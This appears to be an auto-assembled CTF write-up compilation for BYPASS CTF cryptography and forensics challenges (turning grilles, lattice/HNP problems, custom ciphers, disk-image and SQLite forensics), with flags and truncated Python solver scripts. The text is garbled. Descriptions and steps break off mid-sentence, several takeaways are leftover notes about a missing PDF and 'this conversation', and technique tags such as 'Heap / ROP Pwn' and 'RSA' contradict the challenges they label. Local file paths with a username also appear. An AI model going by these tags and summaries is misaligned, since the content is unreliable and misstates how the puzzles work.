1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not present in `.user_uploaded/` or the scratch directory. Formatting followed the exact Markdown template provided in the prompt instructions. 2.

---

### The Broken Compass

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** VCD / Logic Trace, ELF / Binary RE, SAT / Z3 Solver

## Challenge Description
> Approach-First Classical Cryptanalysis: 20×20 Fleissner Turning-Grille Jigsaw Reconstruction, 4-Orbit Scar Recovery & Three-Burst Dial Decoding

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
The Broken Compass is a self-contained offline HTML cryptanalysis workbench (The_Broken_Compass.html, 44,815 bytes) modeling a shattered 20×20 Fleissner turning grille, two conflicting compass dials (WREN vs. MOTH), and three intercepted 20×20 character grids (EMBER, QUARRY, CACHE).

**Recon & Observations:** Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Step-by-Step Approach / Exploit / Math
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

1. Executive Summary: The Broken Compass is a self-contained offline HTML cryptanalysis workbench (The_Broken_Compass.html, 44,815 bytes) modeling a shattered 20×20 Fleissner turning grille, two conflic
2. Grille Assembly & 4-Orbit Invariant Recovery: The journal rules specify that the copper rivet on REED sits at upper-left (0,0), dark 'F' marks belong exclusively on the outer 20×20 frame boundary,...
3. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding.
4. Lessons Learned & Hardening: Exploit Classical Invariants: Classical turning grilles enforce an exact 1-per-4-orbit aperture invariant that turns missing/damaged cells into deterministic algebraic...

## Verified Flag
```text
BYPASS_CTF{IT_WAS_TURNING_GRILLE_CIPHER_007}
```

## Takeaway
Exploit Classical Invariants: Classical turning grilles enforce an exact 1-per-4-orbit aperture invariant that turns missing/damaged cells into deterministic algebraic deductions once geometry is fixed.

---

### The Last Ration

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Heap / ROP Pwn

## Challenge Description
> Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discrepancies li

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Cryptography/last ration/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/last%20ration)
- **Key Artifacts:** `align.py`, `alignment.log`, `build_lattice.py`, `decrypt.py`, `last_ration_replay.zip`

## Challenge Overview & Key Insight
Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discrepancies lies the last surviving transmission.

**Recon & Observations:** Analyzed provided Cryptography artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `salt_lake.py` implements a multi-party hidden number problem (HNP) combined with projective ticket aliasing. Three dispatchers share 64 secret 2-byte core values and each holds 8 independent 2-byte local values. Each dispatcher publishes its 72 ticket labels after applying an independent Möbius transformation over $\mathbb{F}_{2^{31}-1}$ and shuffling them, along with 26 truncated linear combinations (receipts) over a distinct 61-bit prime modulus.

1. 1. The Last Ration: Points: 200 Author: `jasuskixd`
2. Challenge Description: > Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discre
3. Solution: #### Challenge Overview `salt_lake.py` implements a multi-party hidden number problem (HNP) combined with projective ticket aliasing. Three dispatchers share 64 secret 2-
4. C. Missing Information: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation. 2. Official Challenge Category: The prompt for The Last Ration did n

## Key Commands / Script
```python
import json
import random

TAG_FIELD = 2147483647
SCRATCH = "/home/gulshan-yadav/.gemini/antigravity/brain/ece0c1ac-58b3-48f7-bc18-f5452e892df8/scratch"

with open(f"{SCRATCH}/last_ration/quarantine_receipts.json") as f:
    data = json.load(f)

disp = data["dispatchers"]
t0, t1, t2 = disp[0]["tickets"], disp[1]["tickets"], disp[2]["tickets"]

def modinv(x, p=TAG_FIELD):
    return pow(x % p, p - 2, p)

def cross_ratio(x1, x2, x3, x4, p=TAG_FIELD):
    num = ((x1 - x3) * (x2 - x4)) % p
    den = ((x1 - x4) * (x2 - x3)) % p
    return (num * modinv(den, p)) % p

def mobius_from_3(xs, ys, p=TAG_FIELD):
    def to_01inf(p1, p2, p3):
        a = (p2 - p3) % p
        b = (-p1 * a) % p
        c = (p2 - p1) % p
        d = (-p3 * c) % p
        return (a, b, c, d)
    def inv_m(m):
        a, b, c, d = m
        return (d, (-b) % p, (-c) % p, a)
    def mul_m(m1, m2):
        a1, b1, c1, d1 = m1
        a2, b2, c2, d2 = m2
        return (
            (a1*a2 + b1*c2) % p,
            (a1*b2 + b1*d2) % p,
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS{the_last_ration_off_western_avenue_8d168f7023313690cb5ae2066e48d87c}
```

## Takeaway
1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation. 2. Official Challenge Category: The prompt for The Last Ration did not explicitly state the competition category (only title, points `200`, author...

---

### The Shifting Transmission

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, DSP / Audio, SAT / Z3 Solver

## Challenge Description
> The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged transmission ex

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Cryptography/shifting transmission/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/shifting%20transmission)
- **Key Artifacts:** `The_Shifting_Transmission.avi`, `solve.py`, `solver-output.txt`

## Challenge Overview & Key Insight
The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged transmission exposures remain in a recovered recording. Their order has been lost, some orientations are uncertain, and most of their symbols are missing. > > The archive preserves one final encrypted transmission.

**Recon & Observations:** Analyzed provided Cryptography artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview The challenge provides a 65-second Motion JPEG AVI video containing an intro sequence, protocol instructions, ten damaged 5×5 cipher plates ("exposures"), and a 40-character encrypted message. Eight of the ten exposures represent genuine states of a single 5×5 keyed alphabet (`I` and `J` merged as `I`) undergoing a fixed sequence of adjacent row swaps; two exposures are corrupted decoys, and several plates lack an orientation marker.

1. Challenge Description: > The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged trans
2. Solution: #### Challenge Overview The challenge provides a 65-second Motion JPEG AVI video containing an intro sequence, protocol instructions, ten damaged 5×5 cipher plates ("expo
3. Step 1: find column-compatible 8-plate subsets and rotations: names = list(raw_plates.keys()) by_name = { n: [(k, rot(g, k))] if k is not None else [(rk, rot(g, rk)) for rk in range(4)] for n, (g,...
4. Step 2: assign the 8 oriented plates to states[0..7]: p_names = [n for n, _, _ in chosen] p_items = [list(g.items()) for _, _, g in chosen] for perm in itertools.permutations(range(8)):...
5. Step 3: decrypt ciphertext: ct = 'QYUOYXOFOFROXOGFXPSKNFYFOIFWCNKEUFUOVAKN' pt = [] for idx, ch in enumerate(ct): grid = [master[r] for r in states[(idx // 5) % 8]] for r in range(5): for c in range

## Key Commands / Script
```python
import itertools

def rot(d, k):
    for _ in range(k % 4):
        d = {(c, 4 - r): ch for (r, c), ch in d.items()}
    return d

def parse_grid(rows):
    return {
        (r, c): ch
        for r, row in enumerate(rows)
        for c, ch in enumerate(row)
        if ch != '.'
    }

raw_plates = {
    'G9': (parse_grid(['Z..W.', '.E...', 'G...C', '.....', '.B...']), 1),
    'M1': (parse_grid(['..B..', '.R...', 'C....', 'I...H', '.....']), None),
    'W2': (parse_grid(['.....', '....N', '.....', '....L', '..XVK']), None),
    'Q3': (parse_grid(['...O.', '...T.', '.X.V.', '.P...', 'L....']), 1),
    'H5': (parse_grid(['..B..', '...A.', 'C..G.', '.T..M', '...Z.']), None),
    'K6': (parse_grid(['...N.', '.....', '...C.', '.E...', '..ZF.']), None),
    'F2': (parse_grid(['.Z...', '.....', '...QP', '...D.', '...B.']), 1),
    'B7': (parse_grid(['.....', 'M..I.', '.....', 'S....', '..B.V']), None),
    'C3': (parse_grid(['O....', '.E...', 'Z....', '...V.', '...YN']), None),
    'D8': (parse_grid(['....Z', '....U', '.V...', 'S....', '....F']), 0),
}

states = [
    [0, 1, 2, 3, 4],
    [1, 0, 2, 3, 4],
    [1, 2, 0, 3, 4],
    [1, 2, 3, 0, 4],
    [1, 2, 3, 4, 0],
    [2, 1, 3, 4, 0],
    [2, 3, 1, 4, 0],
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{ashes_remember_every_footstep_through_the_snow}
```

## Takeaway
The following items are unavailable from this conversation and should be recovered manually if needed for the final team PDF: 1. Official challenge category label for The Shifting Transmission (not included in the prompt text). 3.

---

### The Vaccine Courier

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Reed-Solomon / ECC, RANSAC

## Challenge Description
> Approach-First Cryptographic & Error-Correction Analysis: VAC4 Container Triage, Multi-ECC Record Recovery, F_257 RANSAC/RS & 22-Page Chained Notebook Decryption

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
The Vaccine Courier packages a multi-layer error-correcting and cryptographic transport problem inside a 139,188-byte binary container (The_Vaccine_Courier.dat / media_1798571959905_ba13bcc4.dat). An approach-first workflow begins with non-destructive container triage: verifying the VAC4 magic header, uint32le payload length (139,180 bytes), SHA-256 digest, and embedded JSON structure (records[0..4] and...

**Recon & Observations:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.

## Step-by-Step Approach / Exploit / Math
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.

1. Executive Summary: The Vaccine Courier packages a multi-layer error-correcting and cryptographic transport problem inside a 139,188-byte binary container (The_Vaccine_Courier.dat / media_179857195990
2. Record Recovery & Chained Decryption Pipeline: 3.1 Container Triage & Integrity Verification
3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.
4. Lessons Learned & Hardening: Container Integrity Checks: Always validate container magic bytes, explicit length prefixes (uint32le), and SHA-256 digests in read-only mode before parsing embedded...

## Verified Flag
```text
BYPASS_CTF{50m3wh3r3_83y0nd_7h3_w4ll}
```

## Takeaway
Container Integrity Checks: Always validate container magic bytes, explicit length prefixes (uint32le), and SHA-256 digests in read-only mode before parsing embedded JSON or binary payloads.

---

### VANTAGE

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** AES-GCM, GF(2) / Linear Algebra, ELF / Binary RE

## Challenge Description
> Approach-First Algebraic Cryptanalysis: GF(2)-Linear S-Box Reduction, Known-Plaintext CTR Key Cancellation & Full 128-Bit Key Recovery via Gauss-Jordan Elimination

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
VANTAGE implements a custom 128-bit, 10-round SPN block cipher in CTR mode (cipher.py) and provides a captured nonce plus a 76-byte (4.75-block) ciphertext in output.txt. Although the cipher mimics AES-style architecture—with an 8-bit S-box, GF(2^8) MDS/MixColumns diffusion, round-constant XORs, and a 10-round key schedule—an algebraic audit reveals a fatal flaw: the S-box is defined as _rotl8(gmul(x, 0x03), 1),...

**Recon & Observations:** Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Step-by-Step Approach / Exploit / Math
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

1. Executive Summary: VANTAGE implements a custom 128-bit, 10-round SPN block cipher in CTR mode (cipher.py) and provides a captured nonce plus a 76-byte (4.75-block) ciphertext in output.txt. Although
2. Known-Plaintext Keystream & Key Recovery Workflow: 4.1 Step 1 — Keystream Recovery via Known Header (0 Key Queries)
3. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery.
4. Remediation Notes: Enforce Nonlinear Confusion: Replace GF(2)-linear byte transforms (_rotl8(gmul(x, c), k)) with a genuinely nonlinear S-box (such as finite-field inversion x^(-1) in GF(2^8) followe

## Verified Flag
```text
BYPASS_CTF{4ff1n3_c1ph3r_f4k3_sb0x_l1n34r_br34k_129_qu3r13s}
```

## Takeaway
Enforce Nonlinear Confusion: Replace GF(2)-linear byte transforms (_rotl8(gmul(x, c), k)) with a genuinely nonlinear S-box (such as finite-field inversion x^(-1) in GF(2^8) followed by an affine transform, as in AES) so rounds cannot collapse into A*X ^ B*K...

---

### When the Network Went Dark

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL

## Challenge Description
> Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupted signals

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Cryptography/when the network went dark/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/when%20the%20network%20went%20dark)
- **Key Artifacts:** `when_the_network_went_dark.zip`

## Challenge Overview & Key Insight
Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupted signals has survived. Flag format: `BYPASS{...}` Provided Resources: - `cordyceps.py` - `recovered_signal.json` The files were supplied in `when_the_network_went_dark.zip`.

**Recon & Observations:** Inspection of `cordyceps.py` establishes the challenge parameters: The generator creates twelve captures, one for each modulus in `Q`. Each capture contains rows of the form: where `t` is a profile index, `g` is a multiplier, `a` is a 38-element vector, and `b` is a six-element modular observation.

## Step-by-Step Approach / Exploit / Math
1. Inspect the generator and capture structure. The supplied files were `cordyceps.py` and `recovered_signal.json`. The generator established the dimensions, modulus list, profile construction, modular observation equation and transmission format. 2. Combine the twelve modular captures. Observations from all twelve moduli were combined into a common lattice. This exploited the shared hidden profile structure across captures rather than treating each modular system independently.

1. When the Network Went Dark: Points: 200 Author: `jasuskixd` Category: Cryptography — Lattice Reduction
2. Challenge Description: > Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupte
3. Challenge Overview: The challenge generated twelve modular captures containing noisy linear observations of hidden structured profiles. The objective was to recover the shared hidden profile
4. Tools Used: - Python 3 - Lattice reduction using LLL - SHA-256 - SHAKE-256 - HMAC-SHA256 - JSON serialization Unavailable: The exact LLL implementation/library, version, solver scrip
5. Initial Observations: Inspection of `cordyceps.py` establishes the challenge parameters: The generator creates twelve captures, one for each modulus in `Q`. Each capture contains rows of the f

## Key Commands / Script
```python
stream = hashlib.shake_256(
    b"radio\x00" + key + nonce
).digest(len(flag))

ciphertext = bytes(a ^ b for a, b in zip(flag, stream))

tag = hmac.digest(
    key,
    b"verify\x00" + nonce + ciphertext,
    "sha256"
)
```

## Verified Flag
```text
BYPASS{the_infection_outlived_the_network_bb44fd920c4bb893a5893dbd70065310}
```

## Takeaway
The recovered flag is: Verification: The computed HMAC-SHA256 exactly matches the authentication tag contained in the transmission. The flag is reported as cryptographically verified, not guessed.

---

## Forensics

### A Photograph of Sarah

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** AES-GCM, Lattice / LLL, RSA, GF(2) / Linear Algebra

## Challenge Description
> A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photographs. Several

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Forensics/A Photograph of Sarah/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/A%20Photograph%20of%20Sarah)
- **Key Artifacts:** `A_Photograph_for_Sarah.bmp`, `notebook-output.txt`, `token-recovery.txt`

## Challenge Overview & Key Insight
A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photographs. Several of the exposures look distorted, while others have tiny differences that seem deliberate. Someone used the surviving image record to preserve a message that could not safely be written on paper.

**Recon & Observations:** Analyzed provided Forensics artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview The objective is to recover a hidden flag from a multi-stage forensic/steganographic BMP file. The image contains an embedded trailing payload (`PHOT4`) holding calibration metadata for 8 paired `19×19` grayscale image panels and a 21-page encrypted notebook (`sealed field notes`). Solving the BMP panels produces the initial 40-byte hex token, which decrypts page 1.

1. Challenge Description: > A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photograph
2. Solution: #### Challenge Overview The objective is to recover a hidden flag from a multi-stage forensic/steganographic BMP file. The image contains an embedded trailing payload (`P
3. C. Missing Information: 1. Official Challenge Category: The original challenge prompt did not specify a category label (e.g., Forensics, Steganography, Misc, or Crypto). Confirm the official cat

## Key Commands / Script
```python
import json, hashlib, hmac, base64, struct, zlib

with open("phot4.json") as f:
    NB = json.load(f)["notebook"]
SALT = bytes.fromhex(NB["salt"])

def decrypt_and_save(n, prev_answer):
    page = NB["pages"][n-1]
    assert page["number"] == n
    key = hashlib.sha256(prev_answer.encode("utf-8") + SALT).digest()
    ct = base64.b64decode(page["body"])
    ks = bytearray()
    counter = 0
    while len(ks) < len(ct):
        ks.extend(hmac.new(key, struct.pack(">HI", n, counter), hashlib.sha256).digest())
        counter += 1
    pt = zlib.decompress(bytes(a ^ b for a, b in zip(ct, ks)))
    assert hashlib.sha256(pt).hexdigest() == page["sha256"], f"SHA mismatch on page {n}"
    text = pt.decode("utf-8")
    with open(f"page_{n:02d}.txt", "w") as f:
        f.write(text)
    print(f"=== PAGE {n} (len={len(text)}) ===")
    try:
        obj = json.loads(text)
        print("Description:\n", obj.get("description", ""))
        for k, v in obj.items():
            if k in ("description", "evidence"):
                continue
            print(f"  {k}: {v}")
        if "evidence" in obj:
            print("Evidence:")
            for e in obj["evidence"]:
                extra = ""
                if "base64" in e: extra += f" b64={len(e['base64'])}"
                if "json" in e: extra += f" json_keys={list(e['json'].keys()) if isinstance(e['json'], dict) else type(e['json']).__name__}"
                if "text" in e: extra += f" text_len={len(e['text'])}"
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{4_m3m0ry_7h3_w0rld_c4nn07_3r453}
```

## Takeaway
1. Official Challenge Category: The original challenge prompt did not specify a category label (e.g., Forensics, Steganography, Misc, or Crypto). Confirm the official category from the competition scoreboard. 2.

---

### Ashen Testament

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> Provided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, zero remain

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Forensics/Ashen Testament/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/Ashen%20Testament)
- **Key Artifacts:** `Ashen_Testament.img`, `dispatch-output.txt`, `solver-output.txt`

## Challenge Overview & Key Insight
Provided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, zero remainder) - SHA-256: `230a93418c5a1c12889c1f7135a2688a4831a8ea935a435fc5baded7737be306` - No external URLs were provided.

**Recon & Observations:** Analyzed provided Forensics artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `PLF2`): A dual-medium, clock-offset, hash-chained record log (with decoy forks and corrupted sectors) that hides a zlib-compressed dispatch token (`DISPATCH-...`). 2. Layer 2 (`PLV4` / `PLX4` / `PLR4`): A 55-stage chained archive where each `PLX4` stream is encrypted by XORing with `SHAKE256("AT" previous)` and zlib-compressed.

1. Challenge Description: Provided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, z
2. Solution: #### Challenge Overview `Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `P
3. C. Missing Information: 3. Standalone Per-Stage Scripts: Stages 1–54 were solved via inline `python3` heredocs rather than saved standalone `.py` files (though `driver.py`, `chain_payload.bin`,

## Key Commands / Script
```python
#!/usr/bin/env python3
import struct, zlib, hashlib, json, sys, os
from collections import defaultdict

IMG_PATH = '/home/gulshan/.gemini/antigravity/brain/fcedb636-6126-46dd-b9f8-f2ced5506d7d/.user_uploaded/media_1798320775348_949af318.img'
STATE_PATH = '/home/gulshan/.gemini/antigravity/brain/fcedb636-6126-46dd-b9f8-f2ced5506d7d/scratch/state.json'

_PLX_CACHE = None

def load_plx():
    global _PLX_CACHE
    if _PLX_CACHE is not None:
        return _PLX_CACHE
    data = open(IMG_PATH, 'rb').read()
    n_sec = len(data) // 512
    plx_by_a = defaultdict(dict)
    plx_total_c = {}
    for i in range(n_sec):
        sec = data[i*512:(i+1)*512]
        if sec[:4] != b'PLX4':
            continue
        a, b, c, length = struct.unpack('>HHHH', sec[4:12])
        if 12 + length + 4 > 512:
            continue
        crc = struct.unpack('>I', sec[12+length:12+length+4])[0]
        if crc != (zlib.crc32(sec[:12+length]) & 0xffffffff):
            continue
        plx_by_a[a][b] = sec[12:12+length]
        plx_total_c[a] = c
    _PLX_CACHE = {a: b''.join(plx_by_a[a][b] for b in range(plx_total_c[a])) for a in plx_by_a}
    return _PLX_CACHE

def unpack_stage(seq, prev_str):
    plx = load_plx()
    ct = plx[seq]
    ks = hashlib.shake_256(b'AT' + struct.pack('>I', seq) + prev_str.encode('utf-8')).digest(len(ct))
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{ashen_testament_f2bb92ca22d2d6683f745cf3da6b7e86}
```

## Takeaway
3. Standalone Per-Stage Scripts: Stages 1–54 were solved via inline `python3` heredocs rather than saved standalone `.py` files (though `driver.py`, `chain_payload.bin`, and `state.json` containing all 55 verified stage inputs are preserved in the scratch...

---

### Boston Ash Archive

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, Reed-Solomon / ECC, SQLite Forensics, SQLi / Web

## Challenge Description
> Approach-First Nested SQLite & Cryptographic Forensics: GF(256) Reed-Solomon Recovery, XOR-Delta Journal Reconstruction, RBL7 Linking & 20-Stage Chained PLR4 Solving

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Forensics/boston-ash-archive/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/boston-ash-archive)
- **Key Artifacts:** `Boston_Ash_Archive.sqlite`

## Challenge Overview & Key Insight
Boston Ash Archive models a burned FEDRA administrative wing archive containing damaged sector fragments, competing revisions, and references to missing records inside Boston_Ash_Archive.sqlite (675,840 bytes). An approach-first forensic workflow preserves the original SQLite artifact in read-only mode while peeling back four encapsulation layers: (1) three nested SQLite volumes recovered sequentially via GF(256)...

**Recon & Observations:** 3.1 Read-Only Triage & Three Nested SQLite Volumes Forensic hygiene begins by opening Boston_Ash_Archive.sqlite strictly in read-only mode (or working on verified copies) so original timestamps, WAL/journal artifacts, and carved fragments remain untouched.

## Step-by-Step Approach / Exploit / Math
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Nested SQLite Volumes, sealed_evidence & 20-Stage PLR4 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

1. Executive Summary: Boston Ash Archive models a burned FEDRA administrative wing archive containing damaged sector fragments, competing revisions, and references to missing records inside Boston_Ash_A
2. Step-by-Step Reconstruction Workflow: 3.1 Read-Only Triage & Three Nested SQLite Volumes
3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Nested SQLite Volumes, sealed_evidence & 20-Stage PLR4 Chain.
4. Remediation & Lessons Learned: Read-Only Evidence Handling: Always inspect archives and SQLite databases in read-only mode (or hash-verified working copies) so carved fragments, unallocated pages,...

## Verified Flag
```text
BYPASS_CTF{c1nd3r5_c4nn07_8ury_7ru7h}
```

## Takeaway
Read-Only Evidence Handling: Always inspect archives and SQLite databases in read-only mode (or hash-verified working copies) so carved fragments, unallocated pages, and journal deltas are never overwritten.

---

### Crosstalk

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** RANSAC, PCAP / Network, Heap / ROP Pwn

## Challenge Description
> Approach-First Network & Crypto Forensics: DNS Transaction ID Covert Channel, Wire-Level Variance Audit & SHA-256 Counter-Mode Keystream Recovery

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
Crosstalk pairs two unmodified forensic artifacts: a 2,072-byte network packet capture (capture.pcap) containing 16 outbound DNS queries and a 512-byte encrypted payload blob (dump.bin). Applying an approach-first workflow—starting with a byte-exact wire audit across all 16 frames—exposes a hex-encoded decoy DNS query name (not_the_real_channel.example.com) and isolates only five varying packet offsets.

**Recon & Observations:** Both source files were inspected in read-only mode on disk and re-hashed after decryption to guarantee zero mutation: 3. PCAP Wire Audit & Covert Key Extraction (capture.pcap) A full wire audit of capture.pcap confirms 16 identical-length 112-byte UDP/DNS A-query packets (total 24 B global header + 16 × (16 B packet header + 112 B frame) = 2,072 B, 0 trailing bytes).

## Step-by-Step Approach / Exploit / Math
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption. Figure 5.2 — User-Provided Verification Screenshot displaying the recovered flag.

1. Executive Summary: Crosstalk pairs two unmodified forensic artifacts: a 2,072-byte network packet capture (capture.pcap) containing 16 outbound DNS queries and a 512-byte encrypted payload blob (dump
2. Artifact & Hash Ledger: Both source files were inspected in read-only mode on disk and re-hashed after decryption to guarantee zero mutation:
3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption.
4. Lessons Learned & Hardening: DNS TXID Covert-Channel Detection: Diffing every byte across uniform network frames quickly isolates covert protocol-header channels such as DNS Transaction IDs even...

## Verified Flag
```text
BYPASS_CTF{dns_txid_br34dcrumb_n0_s1gn4tur3_cr0ss_4rt1f4ct}
```

## Takeaway
DNS TXID Covert-Channel Detection: Diffing every byte across uniform network frames quickly isolates covert protocol-header channels such as DNS Transaction IDs even when query names carry explicit decoys.

---

### FEDRA Blackout Logs

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, RANSAC, ELF / Binary RE, Heap / ROP Pwn

## Challenge Description
> When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, while other s

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Forensics/Fedra blackout logs/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/Fedra%20blackout%20logs)
- **Key Artifacts:** `FEDRA_Blackout_Logs.img`, `dispatch-output.txt`, `inspect_image.py`, `reconstruction-output.txt`, `solver-output.txt`

## Challenge Overview & Key Insight
When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, while other sections contain overlapping copies of the same information. A surviving record of the last completed operation may still exist among the damaged blocks. The challenge is to piece together what the personnel intended to preserve.

**Recon & Observations:** Analyzed provided Forensics artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `FEDRA_Blackout_Logs.img` is a three-layer forensic container: 1. `BLKCAP7` outer disk image: 1,383 CRC32-protected `BSEC` records with bit-permuted/XOR-masked 16-bit sector tags, a 3-level JSON metadata tree (`kind 5` → `kind 4` → `kind 3`), and 205 RAID-5-style XOR-parity extents (`kind 1` data / `kind 2` parity). Reconstructing the extents and zlib-inflating yields a 1,062,912-byte `BLKT2` image. 2.

1. 1. FEDRA Blackout Logs: Points: 150 Author: `jasuskixd`
2. Challenge Description: > When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, whi
3. Solution: #### Challenge Overview `FEDRA_Blackout_Logs.img` is a three-layer forensic container: 1. `BLKCAP7` outer disk image: 1,383 CRC32-protected `BSEC` records with bit-permut
